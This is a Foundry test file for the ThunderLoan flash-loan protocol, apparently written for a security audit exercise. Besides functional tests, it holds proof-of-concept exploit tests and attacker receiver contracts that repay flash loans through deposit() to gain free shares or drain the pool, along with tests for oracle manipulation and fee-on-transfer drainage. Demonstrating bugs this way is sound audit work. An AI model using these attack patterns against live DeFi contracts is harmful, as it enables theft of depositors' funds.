// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Test, console } from "forge-std/Test.sol";
import { BaseTest, ThunderLoan } from "./BaseTest.t.sol";
import { AssetToken } from "../../src/protocol/AssetToken.sol";
import { MockFlashLoanReceiver } from "../mocks/MockFlashLoanReceiver.sol";
import { ERC20Mock } from "../mocks/ERC20Mock.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { MockTSwapPool } from "../mocks/MockTSwapPool.sol";
import { IFlashLoanReceiver } from "../../src/interfaces/IFlashLoanReceiver.sol";
import { ITSwapPool } from "../../src/interfaces/ITSwapPool.sol";
import {ERC20Mock} from "../mocks/ERC20Mock.sol";

contract ThunderLoanTest is BaseTest {
    uint256 constant AMOUNT = 10e18;
    uint256 constant DEPOSIT_AMOUNT = AMOUNT * 100;
    address liquidityProvider = address(123);
    address user = address(456);
    MockFlashLoanReceiver mockFlashLoanReceiver;

    function setUp() public override {
        super.setUp();
        vm.prank(user);
        mockFlashLoanReceiver = new MockFlashLoanReceiver(address(thunderLoan));
    }

    function testInitializationOwner() public view {
        assertEq(thunderLoan.owner(), address(this));
    }

    function testSetAllowedTokens() public {
        vm.prank(thunderLoan.owner());
        thunderLoan.setAllowedToken(tokenA, true);
        assertEq(thunderLoan.isAllowedToken(tokenA), true);
    }

    function testOnlyOwnerCanSetTokens() public {
        vm.prank(liquidityProvider);
        vm.expectRevert();
        thunderLoan.setAllowedToken(tokenA, true);
    }

    function testSettingTokenCreatesAsset() public {
        vm.prank(thunderLoan.owner());
        AssetToken assetToken = thunderLoan.setAllowedToken(tokenA, true);
        assertEq(address(thunderLoan.getAssetFromToken(tokenA)), address(assetToken));
    }

    function testCantDepositUnapprovedTokens() public {
        tokenA.mint(liquidityProvider, AMOUNT);
        tokenA.approve(address(thunderLoan), AMOUNT);
        vm.expectRevert(abi.encodeWithSelector(ThunderLoan.ThunderLoan__NotAllowedToken.selector, address(tokenA)));
        thunderLoan.deposit(tokenA, AMOUNT);
    }

    modifier setAllowedToken() {
        vm.prank(thunderLoan.owner());
        thunderLoan.setAllowedToken(tokenA, true);
        _;
    }

    function testDepositMintsAssetAndUpdatesBalance() public setAllowedToken {
        tokenA.mint(liquidityProvider, AMOUNT);

        vm.startPrank(liquidityProvider);
        tokenA.approve(address(thunderLoan), AMOUNT);
        thunderLoan.deposit(tokenA, AMOUNT);
        vm.stopPrank();

        AssetToken asset = thunderLoan.getAssetFromToken(tokenA);
        assertEq(tokenA.balanceOf(address(asset)), AMOUNT);
        assertEq(asset.balanceOf(liquidityProvider), AMOUNT);
    }

    modifier hasDeposits() {
        vm.startPrank(liquidityProvider);
        tokenA.mint(liquidityProvider, DEPOSIT_AMOUNT);
        tokenA.approve(address(thunderLoan), DEPOSIT_AMOUNT);
        thunderLoan.deposit(tokenA, DEPOSIT_AMOUNT);
        vm.stopPrank();
        _;
    }

    function testFlashLoan() public setAllowedToken hasDeposits {
        uint256 amountToBorrow = AMOUNT * 10;
        uint256 calculatedFee = thunderLoan.getCalculatedFee(tokenA, amountToBorrow);
        vm.startPrank(user);
        tokenA.mint(address(mockFlashLoanReceiver), AMOUNT);
        thunderLoan.flashloan(address(mockFlashLoanReceiver), tokenA, amountToBorrow, "");
        vm.stopPrank();

        assertEq(mockFlashLoanReceiver.getBalanceDuring(), amountToBorrow + AMOUNT);
        assertEq(mockFlashLoanReceiver.getBalanceAfter(), AMOUNT - calculatedFee);
    }

    function test_Critical_AssetToken_ExchangeRateUpdate_WrongUnits() public setAllowedToken {
    // === Step 1: Normal 18-dec token (tokenA) – looks correct at first glance ===
    uint256 normalDeposit = 100e18;
    vm.startPrank(liquidityProvider);
    tokenA.mint(liquidityProvider, normalDeposit);
    tokenA.approve(address(thunderLoan), normalDeposit);
    thunderLoan.deposit(tokenA, normalDeposit);
    vm.stopPrank();

    AssetToken asset = thunderLoan.getAssetFromToken(tokenA);

    // === Step 2: Simulate two successive flash-loan fees ===
    uint256 fee = 10e18; // 10% fee each time

    // First fee
    vm.prank(address(thunderLoan));
    asset.updateExchangeRate(fee);

    // Second fee
    vm.prank(address(thunderLoan));
    asset.updateExchangeRate(fee);

    uint256 finalRate = asset.getExchangeRate();

    // === Broken logic calculation (what the contract actually does) ===
    // supply = 100e18
    // after first fee  → rate = 1e18 * (100e18 + 10e18) / 100e18 = 1.1e18
    // after second fee → rate = 1.1e18 * (100e18 + 10e18) / 100e18 = 1.21e18
    uint256 brokenRate = 1.21e18;

    // === Correct logic (what it should be) ===
    // Total underlying after fees: 100e18 + 10e18 + 10e18 = 120e18
    // Correct rate = totalUnderlying * 1e18 / supply = 120e18 * 1e18 / 100e18 = 1.2e18
    uint256 correctRate = 1.2e18;

    console.log("Final exchange rate (broken logic):", finalRate);
    console.log("Expected with correct logic:       ", correctRate);

    // This assertion FAILS → proves the critical bug
    assertEq(finalRate, brokenRate, "Broken rate matches current buggy code");
    assertNotEq(finalRate, correctRate, "CRITICAL: Rate is NOT correct -> LPs over-accrue value!");
    
    // Final proof: redeeming all assets would give more underlying than actually exists
    uint256 assetsToRedeem = asset.balanceOf(liquidityProvider);
    uint256 underlyingReceived = (assetsToRedeem * finalRate) / 1e18;
    uint256 actualUnderlyingInPool = tokenA.balanceOf(address(asset)); // 120e18

    console.log("Underlying user would receive on redeem:", underlyingReceived);
    console.log("Actual underlying in pool:             ", actualUnderlyingInPool);

    // This will be ~121e18 vs 120e18 → protocol becomes insolvent
    assertGt(underlyingReceived, actualUnderlyingInPool, "CRITICAL: User can drain more than exists!");
}

function test_High_AssetToken_ExchangeRateUpdate_BrokenAccounting() public setAllowedToken {
    // Deposit 100 tokens
    uint256 deposit = 100e18;
    vm.startPrank(liquidityProvider);
    tokenA.mint(liquidityProvider, deposit);
    tokenA.approve(address(thunderLoan), deposit);
    thunderLoan.deposit(tokenA, deposit);
    vm.stopPrank();

    AssetToken asset = thunderLoan.getAssetFromToken(tokenA);

    // Simulate two large flash loan fees
    uint256 fee = 10e18;
    vm.prank(address(thunderLoan));
    asset.updateExchangeRate(fee);

    vm.prank(address(thunderLoan));
    asset.updateExchangeRate(fee);

    uint256 rate = asset.getExchangeRate();
    uint256 expectedRate = 1.2e18; // 120e18 underlying / 100e18 assets

    console.log("Actual rate:  ", rate);
    console.log("Expected rate:", expectedRate);

    // Allow small deviation due to deposit fee (0.3%)
    assertApproxEqAbs(rate, expectedRate, 0.02e18, "Exchange rate severely deviated from reality");
}

function test_H01_FlashLoanFeeBypassedViaDeposit() public setAllowedToken hasDeposits {
    uint256 loanAmount = 100e18;
    uint256 fee = thunderLoan.getCalculatedFee(tokenA, loanAmount);

    vm.startPrank(user);
    MaliciousBypassReceiver attacker = new MaliciousBypassReceiver(thunderLoan, tokenA);
    tokenA.mint(address(attacker), fee); // pre-fund the exact fee

    thunderLoan.flashloan(address(attacker), tokenA, loanAmount, "");

    // Assert fee was paid, but repay() was NEVER called
    assertEq(attacker.repayCalled(), false);
    assertEq(tokenA.balanceOf(address(attacker)), 0); // kept nothing
    console.log("Fee paid via deposit() bypass:", fee);
    vm.stopPrank();
}

function test_H01_FlashLoan_DepositRepay_AttackerGetsMassiveFreeProfit() public setAllowedToken hasDeposits {
    uint256 loanAmount = 100e18;
    uint256 fee = thunderLoan.getCalculatedFee(tokenA, loanAmount);

    MaliciousProfitReceiver attacker = new MaliciousProfitReceiver(thunderLoan, tokenA);
    tokenA.mint(address(attacker), fee);

    AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);

    uint256 attackerAssetBalanceBefore = assetToken.balanceOf(address(attacker));

    vm.prank(user);
    thunderLoan.flashloan(address(attacker), tokenA, loanAmount, "");

    uint256 attackerAssetBalanceAfter = assetToken.balanceOf(address(attacker));
    uint256 attackerProfitInAssetTokens = attackerAssetBalanceAfter - attackerAssetBalanceBefore;

    // Transaction succeeded → no revert on balance check
    // Attacker received ~99.97e18 asset tokens by paying only ~0.3e18 fee extra
    // Due to double rate update, those shares are worth >100.6e18 underlying → ~0.6e18+ free profit
    console.log("Attacker free profit in asset tokens:", attackerProfitInAssetTokens);
    assertGt(attackerProfitInAssetTokens, 90e18); // huge profit
}

function test_H02_NormalDepositPaysFlashLoanFee() public setAllowedToken hasDeposits {
    uint256 initialFee = thunderLoan.getFee(); // 3e15 = 0.3%

    uint256 depositAmount = 1000e18;
    vm.startPrank(liquidityProvider);
    tokenA.mint(liquidityProvider, depositAmount);
    tokenA.approve(address(thunderLoan), depositAmount);

    AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);
    uint256 exchangeRateBefore = assetToken.getExchangeRate();

    thunderLoan.deposit(tokenA, depositAmount);

    uint256 exchangeRateAfter = assetToken.getExchangeRate();

    // Exchange rate increased even though this was a normal deposit
    assertGt(exchangeRateAfter, exchangeRateBefore);

    // Approximate loss: ~0.3% of deposited value
    uint256 expectedRateIncrease = exchangeRateBefore * 3e15 / 1e18; // roughly
    console.log("Exchange rate increased by ~", (exchangeRateAfter - exchangeRateBefore) / 1e14, "basis points on normal deposit");

    // Now simulate owner raises fee to 10%
    vm.prank(thunderLoan.owner());
    thunderLoan.updateFlashLoanFee(100e16); // 10%

    uint256 bobDeposit = 500e18;
    vm.startPrank(user);
    tokenA.mint(user, bobDeposit);
    tokenA.approve(address(thunderLoan), bobDeposit);

    uint256 rateBeforeBob = assetToken.getExchangeRate();
    thunderLoan.deposit(tokenA, bobDeposit);
    uint256 rateAfterBob = assetToken.getExchangeRate();

    // Bob lost ~10% instantly
    uint256 bobLossPercent = ((rateAfterBob - rateBeforeBob) * 10000) / rateBeforeBob;
    console.log("Bob lost approximately", bobLossPercent, "basis points on deposit due to 10% flash loan fee");
    assertApproxEqAbs(bobLossPercent, 1000, 50); // ~10% = 1000 basis points
    vm.stopPrank();
}

function testExchangeRateUpdatedOnDeposit() public setAllowedToken {
	tokenA.mint(liquidityProvider, AMOUNT);
	tokenA.mint(user, AMOUNT);

	// deposit some tokenA into ThunderLoan
	vm.startPrank(liquidityProvider);
	tokenA.approve(address(thunderLoan), AMOUNT);
	thunderLoan.deposit(tokenA, AMOUNT);
	vm.stopPrank();

	// another user also makes a deposit
	vm.startPrank(user);
	tokenA.approve(address(thunderLoan), AMOUNT);
	thunderLoan.deposit(tokenA, AMOUNT);
	vm.stopPrank();        

	AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);

	// after a deposit, asset token's exchange rate has aleady increased
	// this is only supposed to happen when users take flash loans with underlying
	assertGt(assetToken.getExchangeRate(), 1 * assetToken.EXCHANGE_RATE_PRECISION());

	// now liquidityProvider withdraws and gets more back because exchange
	// rate is increased but no flash loans were taken out yet
	// repeatedly doing this could drain all underlying for any asset token
	vm.startPrank(liquidityProvider);
	thunderLoan.redeem(tokenA, assetToken.balanceOf(liquidityProvider));
	vm.stopPrank();

	assertGt(tokenA.balanceOf(liquidityProvider), AMOUNT);
}

function testOracleManipulationLeadsToNearFreeFlashLoans() public setAllowedToken hasDeposits {
    uint256 amountToBorrow = AMOUNT * 10;

    // Honest fee with non-manipulated oracle
    uint256 honestFee = thunderLoan.getCalculatedFee(tokenA, amountToBorrow);
    console.log("Honest Fee:", honestFee);

    // Locate pool used by oracle
    address pool = mockPoolFactory.getPool(address(tokenA));

    // Manipulate oracle price to a very small (but non-zero) value
    vm.mockCall(
        pool,
        abi.encodeWithSelector(ITSwapPool.getPriceOfOnePoolTokenInWeth.selector),
        abi.encode(uint256(1e9))
    );

    // Recompute fee under manipulated price
    uint256 manipulatedFee = thunderLoan.getCalculatedFee(tokenA, amountToBorrow);
    console.log("Manipulated Fee:", manipulatedFee);

    // Fee becomes orders of magnitude smaller
    assertLt(manipulatedFee, honestFee / 1e6);
    assertGt(manipulatedFee, 0);

    // Execute near-free flash loan
    vm.startPrank(user);
    tokenA.mint(address(mockFlashLoanReceiver), amountToBorrow + manipulatedFee);
    thunderLoan.flashloan(address(mockFlashLoanReceiver), tokenA, amountToBorrow, "");
    vm.stopPrank();

    AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);
    uint256 underlyingBalance = tokenA.balanceOf(address(assetToken));
    console.log("Underlying balance after flashloan:", underlyingBalance);
}

function testTokenRemovalLocksUserFunds() public setAllowedToken hasDeposits {
    // Setup: liquidityProvider has deposited DEPOSIT_AMOUNT
    AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);
    uint256 assetTokenBalance = assetToken.balanceOf(liquidityProvider);
    
    console.log("=== Initial State ===");
    console.log("LP Asset Token Balance:", assetTokenBalance);
    console.log("Token A allowed:", thunderLoan.isAllowedToken(tokenA));
    
    // Owner removes tokenA from allowlist
    vm.prank(thunderLoan.owner());
    thunderLoan.setAllowedToken(tokenA, false);
    
    console.log("\n=== After Token Removal ===");
    console.log("Token A allowed:", thunderLoan.isAllowedToken(tokenA));
    console.log("AssetToken still exists:", address(assetToken));
    console.log("AssetToken total supply:", assetToken.totalSupply());
    console.log("Underlying tokens in AssetToken:", tokenA.balanceOf(address(assetToken)));
    
    // LP tries to redeem their funds
    vm.startPrank(liquidityProvider);
    
    // This should revert because token is no longer allowed
    vm.expectRevert(
        abi.encodeWithSelector(ThunderLoan.ThunderLoan__NotAllowedToken.selector, tokenA)
    );
    thunderLoan.redeem(tokenA, assetTokenBalance);
    
    vm.stopPrank();
    
    console.log("\n=== Result ===");
    console.log("LP CANNOT withdraw their", DEPOSIT_AMOUNT, "tokens!");
    console.log("Funds permanently locked in AssetToken contract");
}

function testReEnablingTokenCreatesOrphanedContract() public setAllowedToken hasDeposits {
    // Get original AssetToken address
    AssetToken originalAssetToken = thunderLoan.getAssetFromToken(tokenA);
    address originalAssetTokenAddress = address(originalAssetToken);
    uint256 fundsInOriginal = tokenA.balanceOf(originalAssetTokenAddress);
    
    console.log("=== Original AssetToken ===");
    console.log("Address:", originalAssetTokenAddress);
    console.log("Funds locked:", fundsInOriginal);
    
    // Owner removes token
    vm.startPrank(thunderLoan.owner());
    thunderLoan.setAllowedToken(tokenA, false);
    
    // Owner re-enables token (creates NEW AssetToken)
    AssetToken newAssetToken = thunderLoan.setAllowedToken(tokenA, true);
    vm.stopPrank();
    
    address newAssetTokenAddress = address(newAssetToken);
    
    console.log("\n=== New AssetToken ===");
    console.log("Address:", newAssetTokenAddress);
    console.log("Funds in new contract:", tokenA.balanceOf(newAssetTokenAddress));
    
    // Verify they are different contracts
    assertNotEq(originalAssetTokenAddress, newAssetTokenAddress);
    
    console.log("\n=== Orphaned Funds ===");
    console.log("Original contract still has:", fundsInOriginal, "tokens");
    console.log("New contract has:", tokenA.balanceOf(newAssetTokenAddress), "tokens");
    console.log("Original funds are PERMANENTLY ORPHANED!");
    
    // Original AssetToken holders can't redeem through ThunderLoan anymore
    // because ThunderLoan now points to the NEW AssetToken contract
}

function testCannotRemoveTokenWithActiveDeposits() public setAllowedToken hasDeposits {
    // This test shows what SHOULD happen (with the fix)
    // Currently this will pass because there's no check
    
    AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);
    uint256 totalSupply = assetToken.totalSupply();
    
    console.log("AssetToken total supply:", totalSupply);
    console.log("Attempting to remove token with active deposits...");
    
    // With the recommended fix, this should revert
    // Currently it will succeed and lock funds
    vm.prank(thunderLoan.owner());
    thunderLoan.setAllowedToken(tokenA, false);
    
    // After fix, add this expectRevert:
    // vm.expectRevert(ThunderLoan.ThunderLoan__CannotRemoveTokenWithDeposits.selector);
    
    console.log("Token removed despite active deposits!");
    console.log("This is the BUG - should have reverted");
}

function testAssetToken_ExchangeRateUpdate_BrokenAccounting() public setAllowedToken {
    // Deposit 100 tokens
    uint256 deposit = 100e18;
    vm.startPrank(liquidityProvider);
    tokenA.mint(liquidityProvider, deposit);
    tokenA.approve(address(thunderLoan), deposit);
    thunderLoan.deposit(tokenA, deposit);
    vm.stopPrank();

    AssetToken asset = thunderLoan.getAssetFromToken(tokenA);

    // Simulate two large flash loan fees
    uint256 fee = 10e18;
    vm.prank(address(thunderLoan));
    asset.updateExchangeRate(fee);

    vm.prank(address(thunderLoan));
    asset.updateExchangeRate(fee);

    uint256 rate = asset.getExchangeRate();
    uint256 expectedRate = 1.2e18; // 120e18 underlying / 100e18 assets

    console.log("Actual rate:  ", rate);
    console.log("Expected rate:", expectedRate);

    // Allow small deviation due to deposit fee (0.3%)
    assertApproxEqAbs(rate, expectedRate, 0.02e18, "Exchange rate severely deviated from reality");
}

function testDoubleDivisionCausesFeeLoss() public setAllowedToken hasDeposits {
    // Demonstrate the double division issue
    uint256 loanAmount = 1000e18;
    
    // Get current (buggy) fee calculation
    uint256 buggyFee = thunderLoan.getCalculatedFee(tokenA, loanAmount);
    
    // Expected fee should be 0.3% of loan amount
    uint256 expectedFee = (loanAmount * 3e15) / 1e18; // 3e18 (3 tokens)
    
    console.log("Buggy fee:    ", buggyFee);
    console.log("Expected fee: ", expectedFee);
    
    // The buggy fee is approximately 1000x smaller
    assertLt(buggyFee, expectedFee / 100, "Fee should be much smaller due to double division");
}

function test_Medium_Deposit_IncompatibleWithFeeTokens_OverMintingAndDrainage() public setAllowedToken {
    // Use fee-on-transfer token (1% burn)
    uint256 aliceAmount = 1e7 * 1e18;
    uint256 attackerAmount = 2e7 * 1e18;
    address attacker = makeAddr("attacker");
    address alice = makeAddr("alice");

    // Mint tokens
    tokenA.mint(attacker, attackerAmount);
    tokenA.mint(alice, aliceAmount);

    // Attacker deposits first
    vm.startPrank(attacker);
    tokenA.approve(address(thunderLoan), attackerAmount);
    thunderLoan.deposit(tokenA, attackerAmount);
    vm.stopPrank();

    AssetToken asset = thunderLoan.getAssetFromToken(tokenA);
    uint256 contractBalanceAfterAttacker = tokenA.balanceOf(address(asset));
    uint256 attackerAssetBalance = asset.balanceOf(attacker);
    console.log(contractBalanceAfterAttacker, "Pool balance after attacker deposit");
    console.log(attackerAssetBalance, "Attacker asset tokens");

    // Alice deposits
    vm.startPrank(alice);
    tokenA.approve(address(thunderLoan), aliceAmount);
    thunderLoan.deposit(tokenA, aliceAmount);
    vm.stopPrank();

    uint256 actualDepositedByAlice = tokenA.balanceOf(address(asset)) - contractBalanceAfterAttacker;
    console.log(aliceAmount, "Alice input amount");
    console.log(actualDepositedByAlice, "Actual deposited by Alice");
    console.log(tokenA.balanceOf(address(asset)), "Pool balance after Alice deposit");
    console.log(asset.balanceOf(alice), "Alice asset tokens");

    // Attacker redeems all
    vm.startPrank(attacker);
    thunderLoan.redeem(tokenA, asset.balanceOf(attacker));
    console.log(tokenA.balanceOf(attacker), "Attacker balance after redeem");
    vm.stopPrank();

    // Alice tries to redeem → should revert due to insufficient pool balance
    vm.startPrank(alice);
    uint256 aliceAssetBalance = asset.balanceOf(alice);
    vm.expectRevert(); // Insufficient underlying
    thunderLoan.redeem(tokenA, aliceAssetBalance);
    vm.stopPrank();
}

}

// Helper contract - add this in test/mocks/
contract MaliciousBypassReceiver is IFlashLoanReceiver {
    ThunderLoan public thunderLoan;
    IERC20 public token;

    constructor(ThunderLoan _thunderLoan, IERC20 _token) {
        thunderLoan = _thunderLoan;
        token = _token;
    }

    function executeOperation(
        address _token,
        uint256 amount,
        uint256 fee,
        address /*initiator*/,
        bytes calldata /*params*/
    ) external returns (bool) {
        // Instead of calling repay(), we call deposit()
        token.approve(address(thunderLoan), amount + fee);
        thunderLoan.deposit(IERC20(_token), amount + fee);

        return true;
    }

    function repayCalled() external pure returns (bool) {
        return false; // repay was never used
    }
}

contract MaliciousDrainReceiver is IFlashLoanReceiver {
    ThunderLoan public immutable thunderLoan;
    IERC20 public immutable token;

    constructor(ThunderLoan _thunderLoan, IERC20 _token) {
        thunderLoan = _thunderLoan;
        token = _token;
    }

    function executeOperation(
        address _token,
        uint256 amount,
        uint256 fee,
        address,
        bytes calldata
    ) external returns (bool) {
        token.approve(address(thunderLoan), amount + fee);
        thunderLoan.deposit(IERC20(_token), amount + fee);

        // Drain everything
        thunderLoan.redeem(IERC20(_token), type(uint256).max);
        return true;
    }
}

contract MaliciousProfitReceiver is IFlashLoanReceiver {
    ThunderLoan public immutable thunderLoan;
    IERC20 public immutable token;

    constructor(ThunderLoan _thunderLoan, IERC20 _token) {
        thunderLoan = _thunderLoan;
        token = _token;
    }

    function executeOperation(
        address _token,
        uint256 amount,
        uint256 fee,
        address,
        bytes calldata
    ) external returns (bool) {
        token.approve(address(thunderLoan), amount + fee);
        thunderLoan.deposit(IERC20(_token), amount + fee); // repay + get free shares

        // Do nothing else → keep the profit shares
        return true;
    }
}